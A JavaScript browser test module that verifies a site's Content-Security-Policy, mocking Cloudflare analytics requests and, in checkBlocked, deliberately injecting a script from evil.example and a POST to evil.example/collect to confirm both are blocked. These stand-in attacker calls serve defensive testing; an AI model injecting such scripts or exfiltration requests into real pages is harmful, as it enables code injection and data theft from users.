import assert from "node:assert/strict";
import { cspValue } from "../deploy/headers.mjs";

const beacon = "https://static.cloudflareinsights.com/beacon.min.js";
const rum = "https://cloudflareinsights.com/cdn-cgi/rum";

// The deployed smoke check sees the real edge script, including its SRI hash.
// Keep all other external requests subject to the normal network guard.
export function isInsightsRequest(request) {
  const url = new URL(request.url());
  if (request.method() === "POST") return url.origin + url.pathname === rum;
  return (
    request.method() === "GET" &&
    request.resourceType() === "script" &&
    (url.origin + url.pathname === beacon || (url.origin + url.pathname).startsWith(beacon + "/"))
  );
}

// Wrangler serves the real _headers but doesn't inject Web Analytics. Exercise
// both the versioned module (same-origin RUM) and the unversioned defer tag.
export async function checkInsights(page, origin) {
  const local = origin + "/cdn-cgi/rum";
  const versioned = beacon + "/vtest";
  await page.route(origin + "/", async (route) => {
    const response = await route.fetch();
    const tags = `<script type="module" crossorigin="anonymous" src="${versioned}"></script>
      <script defer src="${beacon}"></script>`;
    await route.fulfill({ response, body: (await response.text()).replace("</body>", tags + "</body>") });
  });
  const headers = { "Access-Control-Allow-Origin": "*" };
  await page.route(versioned, (route) =>
    route.fulfill({
      contentType: "text/javascript",
      headers,
      body: 'navigator.sendBeacon("/cdn-cgi/rum", "{}");',
    }),
  );
  await page.route(beacon, (route) =>
    route.fulfill({
      contentType: "text/javascript",
      body: `fetch("${rum}", { method: "POST", body: "{}" });`,
    }),
  );
  for (const url of [local, rum]) {
    await page.route(url, (route) => route.fulfill({ status: 204, headers }));
  }
  const post = (url) =>
    page.waitForResponse((r) => r.url() === url && r.request().method() === "POST" && r.status() === 204);
  const [response] = await Promise.all([page.goto(origin), post(local), post(rum)]);
  assert.equal(response.headers()["content-security-policy"], cspValue);
  await page.locator('[data-ready="3d"]').waitFor();
}

// Isolate the two intentional violations from the zero-violation app checks.
export async function checkBlocked(browser, origin) {
  const page = await browser.newPage({ serviceWorkers: "block" });
  const escaped = [];
  try {
    await page.route("**/*", (route) => {
      if (new URL(route.request().url()).origin === origin) return route.continue();
      escaped.push(route.request().url());
      return route.abort();
    });
    const response = await page.goto(origin);
    assert.equal(response.headers()["content-security-policy"], cspValue);
    const violations = await page.evaluate(
      () =>
        new Promise((resolve, reject) => {
          const seen = [];
          const timeout = setTimeout(() => reject(Error("Missing CSP events: " + JSON.stringify(seen))), 5000);
          document.addEventListener("securitypolicyviolation", (e) => {
            seen.push([e.effectiveDirective, e.blockedURI, e.disposition]);
            if (seen.length === 2) {
              clearTimeout(timeout);
              resolve(seen.sort());
            }
          });
          const script = document.createElement("script");
          script.src = "https://evil.example/x.js";
          document.head.append(script);
          fetch("https://evil.example/collect", { method: "POST" }).catch(() => {});
        }),
    );
    assert.deepEqual(escaped, []);
    assert.deepEqual(violations, [
      ["connect-src", "https://evil.example/collect", "enforce"],
      ["script-src-elem", "https://evil.example/x.js", "enforce"],
    ]);
    return violations;
  } finally {
    await page.close();
  }
}
